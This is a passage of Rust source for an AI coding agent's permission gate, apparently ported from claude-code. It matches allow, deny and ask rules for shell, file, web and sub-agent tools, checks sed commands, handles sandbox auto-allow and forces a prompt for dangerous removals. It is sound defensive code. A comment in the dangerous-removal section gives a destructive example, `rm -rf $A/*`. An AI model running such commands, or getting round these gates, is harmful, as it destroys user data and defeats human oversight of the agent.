            } else {
                rule.value.tool_name == tool_name
                    || rule.value.rule_content.as_ref().is_some_and(|content| {
                        native_rule_content_alias_matches_for_permission(
                            rule,
                            tool_name,
                            content,
                            self.tool_aliases.as_ref(),
                        )
                    })
            });
        };
        let pattern_units = match rule.value.rule_content_units() {
            Some(units) => units,
            None if rule.value.rule_content.is_none() => {
                // PERM.2 — tool-wide rule → tool-name match, INCLUDING the MCP
                // server-level prefix match (claude-code `toolMatchesRule`: rule
                // `mcp__server` matches tool `mcp__server__tool`; `mcp__server__*`
                // matches all of that server's tools). GLOB-01: DENY/ASK rules also
                // glob-match (`h8`/`kqe` pass `globMatching:!0`); ALLOW rules do not
                // (`nes` default opts).
                return kind(self.native_tool_wide_rule_matches(rule, tool_name));
            }
            // A malformed/non-string content rule is not tool-wide. In
            // particular, never broaden an exact source rule whose units the
            // current matcher cannot interpret.
            None => return RulePatternMatch::NoMatch,
        };
        // GENFIELD-01: generic `field:pattern` content matcher (claude-code
        // `Mjr`), used by the DENY and ASK content walks ONLY (`Mjr(o,e,t,"deny")`
        // / `Mjr(o,e,t,"ask")` — never the allow walk). A content rule of the form
        // `field:pattern` matches when: the rule targets this tool, the field is
        // NOT the tool's dedicated `ruleContentField` (those keep their dedicated
        // matchers below), the input OWNS that field as a primitive, and the
        // pattern glob-matches (`_pi`) the stringified, trimmed value. This lets
        // `deny:["Agent(subagent_type:foo*)"]` / `deny:["WebSearch(query:*secret*)"]`
        // match, which the dedicated-key logic below cannot express. Gated on
        // DENY/ASK (over-restrict only — never broadens an allow).
        if rule_uses_glob(rule)
            && rule_content_tool_name_matches(rule, tool_name, self.tool_aliases.as_ref())
        {
            if let Some((field, pat)) = split_field_pattern_units(&pattern_units) {
                let dedicated_field = tool_rule_content_field(tool_name)
                    .map(|field| field.encode_utf16().collect::<Vec<_>>());
                if dedicated_field.as_deref() != Some(field.as_slice()) {
                    if let Some(value) = input
                        .at_pointer("")
                        .and_then(|object| object.get_property_units(&field))
                        .and_then(crate::source_input::stringify_primitive_units)
                    {
                        let trimmed = crate::source_input::trim_js_units(&value);
                        if crate::source_input::glob_matches_units(&pat, trimmed) {
                            return RulePatternMatch::Match;
                        }
                    }
                }
            }
        }
        let alias_group_ok = self.rule_matches_native_content_alias(rule, tool_name);
        let group_ok = match file_tool_kind(tool_name) {
            FileToolKind::NonFile => {
                // Shell tools: CONTENT rule matches the command (any-subcommand,
                // aggressive stripping). Correct for deny/ask; allow uses the
                // dedicated `shell_allow` aggregation instead of this per-rule
                // path. Other non-file tools keep tool-wide matching.
                if shell_command::is_shell_tool(tool_name) && rule.value.tool_name == tool_name {
                    let Some(command) = input
                        .get_property("command")
                        .and_then(|value| value.code_units().map(|units| units.to_vec()))
                    else {
                        return RulePatternMatch::NoMatch;
                    };
                    return kind(
                        shell_command::rule_matches_any_subcommand_with_candidate_units(
                            &pattern_units,
                            &command,
                            shell_ast_candidates,
                        ),
                    );
                }
                // PERM.3 — other NON-file tools: a CONTENT rule applies ONLY when
                // the rule's content equals the tool-specific content key derived
                // from the input (claude-code per-tool
                // `getRuleByContentsForTool(...).get(ruleContent)` — e.g. WebFetch
                // `domain:{host}`, Agent `{agentType}`). A content rule must NOT
                // match tool-wide; tools without a known content scheme never
                // match on content (fail-safe, so an over-broad rule cannot deny
                // unrelated calls).
                if rule.value.tool_name != tool_name {
                    return RulePatternMatch::NoMatch;
                }
                if tool_name == "Agent" {
                    let actual = input
                        .get_property("subagent_type")
                        .and_then(|value| value.code_units().map(|units| units.to_vec()))
                        .unwrap_or_else(|| "general-purpose".encode_utf16().collect());
                    return kind(actual == pattern_units);
                }
                let Some(key_units) = tool_content_key_units(tool_name, input) else {
                    return RulePatternMatch::NoMatch;
                };
                // WebFetch `domain:` rules support normalization + wildcards
                // (claude-code `y$n`/`v$a`/`bRp`, #31); other content tools
                // (Agent) stay raw-equality.
                return kind(if tool_name == "WebFetch" {
                    domain_rule_matches_units(&pattern_units, &key_units)
                } else {
                    key_units == pattern_units
                });
            }
            FileToolKind::Editor => rule.value.tool_name == "Edit" || alias_group_ok,
            FileToolKind::Reader => {
                rule.value.tool_name == "Read"
                    || (rule.value.tool_name == "Edit"
                        && matches!(rule.behavior, PermissionBehavior::Allow))
                    || alias_group_ok
            }
        };
        if !group_ok {
            return RulePatternMatch::NoMatch;
        }
        let Some(path_units) =
            crate::filesystem::input_path_for_tool_units(tool_name, input, roots)
        else {
            return RulePatternMatch::NoMatch;
        };
        // The polarity is carried OUT of this function, not collapsed here: a
        // `!`-negated rule cancels an earlier match from the same settings
        // source, which only `decide_in_source` can see.
        self.test_file_rule_pattern_units(
            &path_units,
            &pattern_units,
            rule.source,
            rule.behavior,
            roots,
        )
    }

    fn native_tool_wide_rule_matches(&self, rule: &PermissionRule, tool_name: &str) -> bool {
        let proxy_expansion = !matches!(rule.behavior, PermissionBehavior::Allow)
            && !matches!(
                rule.source,
                PermissionRuleSource::CliArg | PermissionRuleSource::ToolsNarrowing
            );
        native_tool_wide_rule_matches(
            &rule.value.tool_name,
            tool_name,
            self.tool_aliases.as_ref(),
            rule_uses_glob(rule),
            proxy_expansion,
        )
    }

    fn rule_matches_native_content_alias(&self, rule: &PermissionRule, tool_name: &str) -> bool {
        let Some(content) = rule.value.rule_content.as_ref() else {
            return false;
        };
        native_rule_content_alias_matches_for_permission(
            rule,
            tool_name,
            content,
            self.tool_aliases.as_ref(),
        )
    }

    fn rule_is_available_in_mode(&self, rule: &PermissionRule, mode: PermissionMode) -> bool {
        (mode != PermissionMode::Auto && !self.apply_auto_mode_restrictions)
            || !crate::dangerous_perms::is_dangerous_classifier_permission_with_flag(
                &rule.value.tool_name,
                &rule.value.rule_content,
                self.classify_all_shell,
            )
    }

    /// First rule in `bucket` (walked highest→lowest source priority) that
    /// applies to this call AND is in the requested tier: `content == false`
    /// selects TOOL-WIDE rules (`rule_content == None`, claude-code
    /// `toolMatchesRule`), `content == true` selects CONTENT rules. Splitting
    /// the tiers lets `authorize` order tool-wide-ask ahead of content-deny as
    /// the TS general checker does.
    fn first_match<'a>(
        &self,
        bucket: &'a HashMap<PermissionRuleSource, Vec<PermissionRule>>,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        input: &Utf16JsonProjection,
        content: bool,
        shell_ast_candidates: &[String],
    ) -> Option<&'a PermissionRule> {
        for src in sources {
            if let Some(rules) = bucket.get(src) {
                if let Some(rule) = decide_in_source(rules, |r| {
                    if r.value.rule_content.is_some() == content {
                        self.rule_match_kind_with_shell_ast(
                            r,
                            tool_name,
                            input,
                            shell_ast_candidates,
                        )
                    } else {
                        RulePatternMatch::NoMatch
                    }
                }) {
                    return Some(rule);
                }
            }
        }
        None
    }

    /// Match Native `nor(context)` for the `sy(context)` fast-path predicate.
    /// Read content denies are active in every source; a tool-wide Read deny
    /// activates it except for the three sources Native filters from `xl`.
    fn native_read_deny_rules_active(&self) -> bool {
        self.deny_rules.iter().any(|(source, rules)| {
            rules.iter().any(|rule| {
                if rule.value.tool_name != "Read" {
                    return false;
                }
                rule.value.rule_content.is_some()
                    || !matches!(
                        source,
                        PermissionRuleSource::ToolsNarrowing
                            | PermissionRuleSource::CliArg
                            | PermissionRuleSource::Command
                    )
            })
        })
    }

    /// Capture Native `Pne`'s Read-rule check and `hS(path, context)`'s held
    /// path check for one spelling in the changed-file route Set. This reads
    /// only live policy state; it does not run a mode fallback, classifier,
    /// prompt transport, or generic tool query.
    pub(crate) fn read_path_policy_check(
        &self,
        path: &Path,
    ) -> lingxi_core::host::permission_gate::ReadPathPolicyCheck {
        use lingxi_core::host::permission_gate::ReadPathPolicyMatch as Match;

        let empty =
            Utf16JsonProjection::parse("{}").expect("generated empty Read input is valid JSON");
        let exact_path = path.to_str();
        let input = exact_path
            .and_then(|path| {
                crate::source_input::with_generated_string_field(&empty, "file_path", path)
            })
            .unwrap_or(empty);
        let tool_wide_sources = native_read_tool_wide_deny_sources();
        let tool_wide_denial = self
            .first_match(
                &self.deny_rules,
                &tool_wide_sources,
                "Read",
                &input,
                false,
                &[],
            )
            .is_some();
        let has_path_deny = self
            .deny_rules
            .values()
            .flatten()
            .any(|rule| rule.value.tool_name == "Read" && rule.value.rule_content.is_some());
        let content_denial = if tool_wide_denial {
            false
        } else if (self.roots.is_none() || exact_path.is_none()) && has_path_deny {
            false
        } else {
            self.first_match(
                &self.deny_rules,
                &SOURCES_BY_PRIORITY,
                "Read",
                &input,
                true,
                &[],
            )
            .is_some()
        };
        let denied_by_read_rule = if tool_wide_denial || content_denial {
            Match::Match
        } else if (self.roots.is_none() || exact_path.is_none()) && has_path_deny {
            Match::Unavailable
        } else {
            Match::NoMatch
        };
        let held_outside = if !self.restricted && !self.block_reads_outside_working_directories {
            Match::NoMatch
        } else if let Some(roots) = self.roots.as_ref() {
            if self.read_path_is_held_outside(path, roots) {
                Match::Match
            } else {
                Match::NoMatch
            }
        } else {
            Match::Unavailable
        };
        lingxi_core::host::permission_gate::ReadPathPolicyCheck {
            denied_by_read_rule,
            held_outside,
        }
    }

    /// Native `hS` is the union of the restricted working-directory check and
    /// the independent `blockReadsOutsideWorkingDirectories` check. Each
    /// predicate compares Native path forms, then consults its own `hie`
    /// allowances.
    fn read_path_is_held_outside(&self, path: &Path, roots: &FsRoots) -> bool {
        if !self.restricted && !self.block_reads_outside_working_directories {
            return false;
        }
        let path_spellings = permission_rule_path_forms(path, roots).spellings;
        if self.restricted
            && !crate::filesystem::native_path_spellings_in_allowed_working_dirs(
                &path_spellings,
                &self.all_working_dirs(roots),
                roots,
            )
            && !path_spellings
                .iter()
                .any(|spelling| self.read_path_hie_allowance(spelling, roots))
        {
            return true;
        }
        if self.block_reads_outside_working_directories
            && !crate::filesystem::native_path_spellings_in_allowed_working_dirs(
                &path_spellings,
                &self.read_block_working_dirs(roots),
                roots,
            )
            && !path_spellings
                .iter()
                .any(|spelling| self.read_path_hie_allowance(spelling, roots))
        {
            return true;
        }
        false
    }

    /// The current `hie` allowances. Roots for Native scratchpad and bundled
    /// skill-reference allowances are not yet published by the host.
    fn read_path_hie_allowance(&self, path: &Path, roots: &FsRoots) -> bool {
        if self.read_block_allowance(path, roots).is_some() {
            return true;
        }
        if !self.restricted && self.block_reads_outside_working_directories {
            let canonical = std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf());
            return crate::filesystem::path_in_working_path(&canonical, &roots.cwd, roots);
        }
        false
    }

    pub(crate) fn denied_search_path_with_plan(
        &self,
        path: &Path,
        plan: Option<&crate::filesystem::PatternCompilationPlan>,
    ) -> lingxi_core::host::permission_gate::ReadPathPolicyMatch {
        use lingxi_core::host::permission_gate::ReadPathPolicyMatch;
        // Search tools inherit path restrictions, not a tool-wide Read deny.
        // In particular, an independently allowed Grep/Glob remains usable.
        if !self
            .deny_rules
            .values()
            .flatten()
            .any(|rule| rule.value.tool_name == "Read" && rule.value.rule_content.is_some())
        {
            return ReadPathPolicyMatch::NoMatch;
        }
        let Some(path) = path.to_str() else {
            return ReadPathPolicyMatch::Unavailable;
        };
        let empty = Utf16JsonProjection::parse("{}").expect("generated empty Read input");
        let input = crate::source_input::with_generated_string_field(&empty, "file_path", path)
            .expect("generated Read path");
        if self
            .first_read_deny_match_with_plan(&SOURCES_BY_PRIORITY, "Read", &input, plan)
            .is_some()
        {
            ReadPathPolicyMatch::Match
        } else if self.roots.is_none() {
            ReadPathPolicyMatch::Unavailable
        } else {
            ReadPathPolicyMatch::NoMatch
        }
    }

    /// Update Native's session-scoped `physicalTwinsByPattern` history.
    pub(crate) fn historical_permission_patterns(&self, root: &Path, pattern: &str) -> Vec<String> {
        let current = crate::filesystem::physical_permission_pattern(root, pattern);
        let mut cache = self
            .physical_permission_patterns
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let twins = cache
            .entry((root.to_path_buf(), pattern.to_owned()))
            .or_default();
        if let Some(current) = current {
            if !twins.contains(&current) {
                twins.push(current);
            }
        }
        twins.clone()
    }

    fn test_file_rule_pattern_units(
        &self,
        path: &[u16],
        pattern: &[u16],
        source: PermissionRuleSource,
        behavior: PermissionBehavior,
        roots: &FsRoots,
    ) -> RulePatternMatch {
        self.test_file_rule_pattern_units_with_plan(path, pattern, source, behavior, roots, None)
    }

    fn test_file_rule_pattern_units_with_plan(
        &self,
        path: &[u16],
        pattern: &[u16],
        source: PermissionRuleSource,
        behavior: PermissionBehavior,
        roots: &FsRoots,
        plan: Option<&crate::filesystem::PatternCompilationPlan>,
    ) -> RulePatternMatch {
        let twins = if behavior == PermissionBehavior::Allow {
            Vec::new()
        } else if let Ok(pattern) = String::from_utf16(pattern) {
            let (pattern, root) = crate::filesystem::pattern_with_root(&pattern, source, roots);
            match (
                crate::filesystem::prepare_permission_pattern(&pattern, behavior),
                root,
            ) {
                (Some(pattern), Some(root)) => self.historical_permission_patterns(&root, &pattern),
                _ => Vec::new(),
            }
        } else {
            Vec::new()
        };
        let direct = crate::filesystem::test_rule_pattern_units_with_plan(
            path, pattern, source, behavior, roots, plan,
        );
        if direct != RulePatternMatch::NoMatch {
            return direct;
        }
        twins
            .into_iter()
            .find_map(|twin| {
                let twin = format!("/{twin}").encode_utf16().collect::<Vec<_>>();
                let matched = crate::filesystem::test_rule_pattern_units_with_plan(
                    path, &twin, source, behavior, roots, plan,
                );
                (matched != RulePatternMatch::NoMatch).then_some(matched)
            })
            .unwrap_or(RulePatternMatch::NoMatch)
    }

    /// Match Read-deny content rules against Native's ordered path spellings:
    /// the supplied lexical path first, then symlink hops and the final landing
    /// path. The path-form loop is outermost because Native completes the full
    /// source-priority walk for each spelling before moving to the next.
    fn first_read_deny_match<'a>(
        &'a self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        input: &Utf16JsonProjection,
    ) -> Option<&'a PermissionRule> {
        self.first_read_deny_match_with_plan(sources, tool_name, input, None)
    }

    fn first_read_deny_match_with_plan<'a>(
        &'a self,
        sources: &[PermissionRuleSource],
        tool_name: &str,
        input: &Utf16JsonProjection,
        plan: Option<&crate::filesystem::PatternCompilationPlan>,
    ) -> Option<&'a PermissionRule> {
        let roots = self.roots.as_ref()?;
        let raw_path = input_path_for_tool(tool_name, input, roots);
        let raw_path_units = crate::filesystem::input_path_for_tool_units(tool_name, input, roots);
        let has_read_path_deny = sources.iter().any(|source| {
            self.deny_rules.get(source).is_some_and(|rules| {
                rules
                    .iter()
                    .any(|rule| rule.value.tool_name == "Read" && rule.value.rule_content.is_some())
            })
        });
        if !has_read_path_deny {
            return None;
        }

        let Some(raw_path) = raw_path else {
            // The source path is a valid JS string but cannot be represented
            // by Rust UTF-8. Match its exact units in-memory; the `Path`/OS
            // resolver is only available after the explicit host path boundary.
            let raw_path_units = raw_path_units?;
            for source in sources {
                let Some(rules) = self.deny_rules.get(source) else {
                    continue;
                };
                if let Some(rule) = decide_in_source(rules, |rule| {
                    if rule.value.tool_name != "Read" {
                        return RulePatternMatch::NoMatch;
                    }
                    let Some(pattern) = rule.value.rule_content_units() else {
                        return RulePatternMatch::NoMatch;
                    };
                    self.test_file_rule_pattern_units_with_plan(
                        &raw_path_units,
                        &pattern,
                        rule.source,
                        rule.behavior,
                        roots,
                        plan,
                    )
                }) {
                    return Some(rule);
                }
            }
            return None;
        };

        let resolved_forms = permission_rule_path_forms(Path::new(raw_path.as_ref()), roots);
        // Native checks partial spellings even when the final path is marked
        // unresolved; the later Read validation converts that state to an ask.
        for spelling in resolved_forms.spellings {
            for source in sources {
                let Some(rules) = self.deny_rules.get(source) else {
                    continue;
                };
                if let Some(rule) = decide_in_source(rules, |rule| {
                    if rule.value.tool_name != "Read" {
                        return RulePatternMatch::NoMatch;
                    }
                    let Some(pattern) = rule.value.rule_content_units() else {
                        return RulePatternMatch::NoMatch;
                    };
                    let Some(spelling) = spelling.to_str() else {
                        return RulePatternMatch::NoMatch;
                    };
                    self.test_file_rule_pattern_units_with_plan(
                        &spelling.encode_utf16().collect::<Vec<_>>(),
                        &pattern,
                        rule.source,
                        rule.behavior,
                        roots,
                        plan,
                    )
                }) {
                    return Some(rule);
                }
            }
        }
        None
    }

    /// EXACT-match allow decision for a shell tool (claude-code
    /// `bashToolCheckExactMatchPermission`, the ALLOW arm). Returns the
    /// highest-priority CONTENT allow rule whose content EXACTLY matches the full
    /// trimmed command — an `Bash(cmd)` exact rule, or a `Bash(prefix:*)` rule
    /// whose bare prefix equals the whole command. Tool-wide allow rules
    /// (`rule_content == None`) are NOT exact matches (TS exact mode matches rule
    /// CONTENT against the command string), so they are skipped here and handled
    /// by the later [`Self::shell_allow`] walk. The match itself lives in
    /// [`shell_command::command_exact_allowed`] (the `matchMode: 'exact'` arm).
    /// Used only for the safety-bypass short-circuit; the reason is the matched
    /// content rule (TS `decisionReason: { type: 'rule', rule }`).
    fn shell_exact_allow(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        sources: &[PermissionRuleSource],
        mode: PermissionMode,
    ) -> Option<&PermissionRule> {
        let command = input.get_property("command")?.code_units()?.to_vec();
        for src in sources {
            if let Some(rules) = self.allow_rules.get(src) {
                if let Some(rule) = rules.iter().find(|r| {
                    self.rule_is_available_in_mode(r, mode)
                        && r.value.tool_name == tool_name
                        && r.value.rule_content_units().is_some_and(|content| {
                            shell_command::command_exact_allowed_source(&[content], &command)
                        })
                }) {
                    return Some(rule);
                }
            }
        }
        None
    }

    /// Allow decision for a shell tool, with compound-command aggregation.
    ///
    /// 1. A TOOL-WIDE allow rule (`Bash` with no content) allows every command.
    /// 2. Otherwise the command is allowed only if EVERY subcommand is covered
    ///    by some CONTENT allow rule (`Bash(npm install:*)` etc.). Gathering
    ///    rules across all sources matches claude-code, where deny/ask/allow
    ///    precedence is by behavior, not source. The reported rule is the
    ///    highest-priority content allow rule.
    fn shell_allow(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        sources: &[PermissionRuleSource],
        mode: PermissionMode,
        tool_local_only: bool,
    ) -> Option<&PermissionRule> {
        // 1. Tool-wide allow → allow everything.
        for src in sources {
            if let Some(rules) = self.allow_rules.get(src) {
                if let Some(rule) = rules.iter().find(|r| {
                    !tool_local_only
                        && self.rule_is_available_in_mode(r, mode)
                        && r.value.tool_name == tool_name
                        && r.value.rule_content.is_none()
                }) {
                    return Some(rule);
                }
            }
        }
        // 2. Content allow aggregation over the command's subcommands.
        let command = input.get_property("command")?.code_units()?.to_vec();
        let mut content_rules: Vec<&PermissionRule> = Vec::new();
        for src in sources {
            if let Some(rules) = self.allow_rules.get(src) {
                for r in rules {
                    if self.rule_is_available_in_mode(r, mode)
                        && r.value.tool_name == tool_name
                        && r.value.rule_content.is_some()
                    {
                        content_rules.push(r);
                    }
                }
            }
        }
        if content_rules.is_empty() {
            return None;
        }
        let contents: Vec<Vec<u16>> = content_rules
            .iter()
            .filter_map(|r| r.value.rule_content_units())
            .collect();
        if shell_command::command_fully_allowed_source(&contents, &command) {
            content_rules.first().copied()
        } else {
            None
        }
    }

    /// `AcceptEdits` bash auto-allow decision (claude-code `checkPermissionMode`
    /// + `ACCEPT_EDITS_ALLOWED_COMMANDS`). Returns:
    /// - `Some(Allow(mode=AcceptEdits))` when EVERY subcommand's base command is
    ///   in [`ACCEPT_EDITS_ALLOWED_COMMANDS`], every `sed` subcommand is
    ///   [`crate::sed_validation::SedVerdict::Safe`] AND no protected file is
    ///   written ([`Self::touches_no_protected_file`]);
    /// - `Some(Ask(Other))` when a `sed` subcommand is otherwise on the
    ///   allowlist BUT its verdict is `Unsafe` (the byte-locked sed ask, 1:1 with
    ///   TS `checkSedConstraints` returning `behavior: 'ask'` ahead of the mode
    ///   auto-allow — a dangerous or out-of-workdir in-place sed prompts even in
    ///   `acceptEdits`);
    /// - `None` when some subcommand's base command is NOT on the allowlist, or a
    ///   protected file is written (the command falls through to the generic mode
    ///   fallback / ask).
    ///
    /// `roots` supplies the working-dir set for the sed containment check
    /// (cwd + [`Self::additional_working_dirs`]).
    fn accept_edits_bash_auto_allow(
        &self,
        command: &str,
        roots: &FsRoots,
    ) -> Option<PermissionResult> {
        let subs = shell_command::split_command(command);
        if subs.is_empty() {
            return None;
        }
        // xDs whole-command sed gate (redirect-borne / over-length): runs ONCE
        // before the per-sed auto-allow pass, gated on there being >=1 sed
        // subcommand — mirroring `_gd` consulting `xDs` before `gpr`.
        if subs.iter().any(|sub| subcommand_is_sed(sub)) {
            if let Some(crate::sed_validation::SedVerdict::Unsafe { message, reason }) =
                crate::sed_validation::sed_redirect_borne_verdict(command)
            {
                return Some(ask_sed_constraint(message, reason));
            }
        }
        // FIRST pass mirrors the TS step ordering (sed-constraints BEFORE the
        // mode auto-allow): an UNSAFE sed subcommand asks immediately, even when
        // another subcommand would otherwise disqualify the whole command from
        // auto-allow. (TS `checkSedConstraints` runs over the whole command and
        // returns its ask before `checkPermissionMode` is consulted at all.)
        let (start, additional) = self.shell_roots(roots);
        for sub in &subs {
            if base_command(sub) == Some("sed") {
                if let crate::sed_validation::SedVerdict::Unsafe { message, reason } =
                    crate::sed_validation::sed_auto_allow_verdict(sub, &start, &additional)
                {
                    return Some(ask_sed_constraint(message, reason));
                }
            }
        }
        // SECOND: every subcommand's base command must be on the allowlist (sed
        // already verified Safe above). Any non-allowlisted base → fall through.
        let all_allowed = subs.iter().all(|sub| {
            base_command(sub).is_some_and(|base| ACCEPT_EDITS_ALLOWED_COMMANDS.contains(&base))
        });
        if all_allowed && self.touches_no_protected_file(command, roots) {
            Some(allow_with_mode(PermissionMode::AcceptEdits))
        } else {
            None
        }
    }

    /// Whether `AcceptEdits` may allow what a command does to files. As for an editor
    /// tool, it must ask about `.git`, `.bashrc` and other protected files (claude-code
    /// checks them in `isPathAllowed`).
    fn touches_no_protected_file(&self, command: &str, roots: &FsRoots) -> bool {
        let (start, additional) = self.shell_roots(roots);
        let targets = crate::command_path_containment::command_path_deny_targets(
            command,
            &start,
            &additional,
        );
        !self.copies_denied_files(&targets, roots)
            && targets
                .into_iter()
                .filter(|target| target.is_write)
                .map(|target| target.resolved)
                .chain(crate::path_constraints::write_redirect_targets(
                    command, &start,
                ))
                .all(|path| check_path_safety_for_auto_edit(&path, roots) == AutoEditSafety::Safe)
    }

    /// Whether a folder is copied or moved in which a rule denies reading a file. The
    /// rule names the place of that file, so it would not hold where the file gets.
    fn copies_denied_files(
        &self,
        targets: &[crate::command_path_containment::CommandPathTarget],
        roots: &FsRoots,
    ) -> bool {
        let places: Vec<_> = self
            .deny_rules
            .values()
            .flatten()
            .filter(|rule| rule.value.tool_name == "Read")
            .filter_map(|rule| {
                let pattern = rule.value.rule_content_text()?;
                crate::filesystem::pattern_place(pattern, rule.source, roots)
            })
            .collect();
        targets
            .iter()
            .filter(|target| target.is_copied)
            .any(|target| {
                let folder = target.resolved.to_lowercase();
                places.iter().any(|place| place.starts_with(&folder))
            })
    }

    /// General sed-constraints ASK (claude-code `checkSedConstraints`, TS step
    /// 5b — runs in EVERY mode). Walks the command's subcommands; for each `sed`
    /// subcommand whose mode-aware verdict
    /// ([`crate::sed_validation::sed_constraint_verdict`], `allow_file_writes`
    /// true iff `AcceptEdits`) is `Unsafe`, returns the byte-locked sed ask. A
    /// `Safe` verdict contributes nothing (returns `None`, falling through to the
    /// mode / read-only layers — 1:1 with the TS `passthrough`). Returns the
    /// FIRST unsafe sed in subcommand order, matching TS.
    fn sed_constraint_ask(
        &self,
        command: &str,
        roots: &FsRoots,
        mode: PermissionMode,
    ) -> Option<PermissionResult> {
        let subs = shell_command::split_command(command);
        // xDs whole-command sed gate (redirect-borne / over-length): runs ONCE
        // before the per-sed constraint loop, gated on there being >=1 sed
        // subcommand — mirroring `_gd` consulting `xDs` before `gpr`.
        if subs.iter().any(|sub| subcommand_is_sed(sub)) {
            if let Some(crate::sed_validation::SedVerdict::Unsafe { message, reason }) =
                crate::sed_validation::sed_redirect_borne_verdict(command)
            {
                return Some(ask_sed_constraint(message, reason));
            }
        }
        let allow_file_writes = mode == PermissionMode::AcceptEdits;
        let (start, additional) = self.shell_roots(roots);
        for sub in subs {
            if base_command(&sub) != Some("sed") {
                continue;
            }
            if let crate::sed_validation::SedVerdict::Unsafe { message, reason } =
                crate::sed_validation::sed_constraint_verdict(
                    &sub,
                    allow_file_writes,
                    &start,
                    &additional,
                )
            {
                return Some(ask_sed_constraint(message, reason));
            }
        }
        None
    }

    /// Shell-only sandbox-auto-allow guard (the 1d layer). `true` iff this is a
    /// shell tool, a [`Self::sandbox_runtime`] config is attached, and the
    /// command would be sandbox-auto-allowed. Non-shell tools / absent config ⇒
    /// `false` (no-op).
    fn shell_sandbox_auto_allows(&self, tool_name: &str, input: &Utf16JsonProjection) -> bool {
        let Some(sandbox) = self.sandbox_runtime.as_ref() else {
            return false;
        };
        if !shell_command::is_shell_tool(tool_name) {
            return false;
        }
        // (review #3) `auto_allows` mirrors claude-code's BashTool-specific
        // sandbox branch and uses bash split/strip semantics; claude never routes
        // PowerShell through it. Excluding PowerShell here keeps the PowerShell
        // path-containment / invalid-parse Ask (a fail-closed guard evaluated
        // later in `authorize`) authoritative, instead of a bash-shaped sandbox
        // auto-allow pre-empting it for an unparseable PowerShell command.
        if tool_name == "PowerShell" {
            return false;
        }
        shell_command::command_from_input(input).is_some_and(|cmd| sandbox.auto_allows(cmd))
    }

    /// The actual 1d sandbox-auto-allow DECISION (claude-code `rLg`'s BAu-vs-WOg
    /// fork), used only at the [`Self::authorize`] allow site. On a
    /// NORMALLY-parsed command this is identical to [`Self::shell_sandbox_auto_allows`]
    /// (the permissive `BAu`/`auto_allows` check). On the TOO-COMPLEX /
    /// parse-abort branch (feature `bash-ast`) it instead runs the STRICT `WOg`
    /// battery ([`crate::sandbox_auto_allow::SandboxAutoAllowConfig::wog_allows_when_too_complex`]) —
    /// CC forks BAu XOR WOg, never both — so a too-complex command that WOg
    /// rejects is NOT auto-allowed and falls through to the too-complex prompt
    /// (PERM-SBX-WOG-02, an under-ask fix).
    ///
    /// NOTE: the tool-wide-ask exemption site ([`Self::authorize`] 1c) keeps
    /// calling the complexity-independent [`Self::shell_sandbox_auto_allows`] —
    /// CC's exemption `y` is C6-only there, and the port's extra `!bau_refuses`
    /// is a safe over-inclusion; the WOg fork must not change that site.
    fn shell_sandbox_auto_allows_decision(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        #[cfg(feature = "bash-ast")] parsed: Option<
            &crate::bash_ast_security::ParseForSecurityResult,
        >,
    ) -> bool {
        let Some(sandbox) = self.sandbox_runtime.as_ref() else {
            return false;
        };
        if !shell_command::is_shell_tool(tool_name) {
            return false;
        }
        if tool_name == "PowerShell" {
            return false;
        }
        let Some(cmd) = shell_command::command_from_input(input) else {
            return false;
        };
        #[cfg(feature = "bash-ast")]
        {
            let parsed_owned;
            let verdict = match parsed {
                Some(p) => p,
                None => {
                    parsed_owned = crate::bash_ast_security::parse_for_security(cmd);
                    &parsed_owned
                }
            };
            if let crate::bash_ast_security::ParseForSecurityResult::TooComplex { reason } = verdict
            {
                return sandbox.wog_allows_when_too_complex(cmd, reason);
            }
        }
        sandbox.auto_allows(cmd)
    }

    /// Shell-only general sed-constraint ASK (the 3-sed layer). Returns the
    /// byte-locked sed ask for the first `Unsafe` sed subcommand, or `None` when
    /// not a shell tool / no roots / no command / every sed is `Safe`.
    fn shell_sed_constraint_ask(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
    ) -> Option<PermissionResult> {
        if !shell_command::is_shell_tool(tool_name) {
            return None;
        }
        let roots = self.roots.as_ref()?;
        let command = shell_command::command_from_input(input)?;
        self.sed_constraint_ask(command, roots, mode)
    }

    /// Shell-only possibly-empty `$VAR` removal FORCED-ASK (the 1e layer) —
    /// claude-code 2.1.205 `GIu`, run inside the too-complex bash-checker branch
    /// `hHg`. Returns the byte-locked `SafetyCheck` ask (with
    /// `classifier_approvable: false`) when the command is (a) classified
    /// `TooComplex` by the AST parser AND (b) contains an `rm`/`rmdir` whose
    /// target is a possibly-empty variable path
    /// ([`crate::dangerous_removal::dangerous_rm_on_variable_path`]); else
    /// `None`. The `TooComplex` gate mirrors `hHg` (CC reaches `GIu` only after
    /// the AST failed to statically resolve the command), so a parseable command
    /// whose variable is resolvable (`A=/tmp; rm -rf $A/*`) is not force-asked.
    #[cfg(feature = "bash-ast")]
    fn shell_dangerous_rm_variable_ask(
        tool_name: &str,
        input: &Utf16JsonProjection,
        parsed: Option<&crate::bash_ast_security::ParseForSecurityResult>,
    ) -> Option<PermissionResult> {
        if !shell_command::is_shell_tool(tool_name) {
            return None;
        }
        let command = shell_command::command_from_input(input)?;
        // Too-complex gate (`hHg` runs `GIu` only on the too-complex branch).
        let too_complex = match parsed {
            Some(p) => {
                matches!(
                    p,
                    crate::bash_ast_security::ParseForSecurityResult::TooComplex { .. }
                )
            }
            None => matches!(
                crate::bash_ast_security::parse_for_security(command),
                crate::bash_ast_security::ParseForSecurityResult::TooComplex { .. }
            ),
        };
        if !too_complex {
            return None;
        }
        // NOTE(telemetry): CC emits `tengu_bash_dangerous_rm_too_complex` here
        // (`hHg`). The permission crate emits no AST-branch tengu events yet —
        // same as the sibling `tengu_bash_ast_too_complex`, which is likewise
        // unemitted — so the emission is deferred to the engine layer.
        if let Some((cmd, target)) =
            crate::dangerous_removal::dangerous_rm_on_variable_path(command)
        {
            return Some(ask_dangerous_rm_variable_path(tool_name, cmd, &target));
        }
        // PARITY 2.1.263 `xmo`: `mtt` first, then `Amo` over the AST's
        // substitutions. Both live on this same too-complex branch, and `Amo`
        // runs ONLY once `mtt` has come back empty.
        let found = crate::dangerous_removal::dangerous_removal_in_substitutions(command)?;
        Some(ask_dangerous_removal_in_substitution(tool_name, &found))
    }

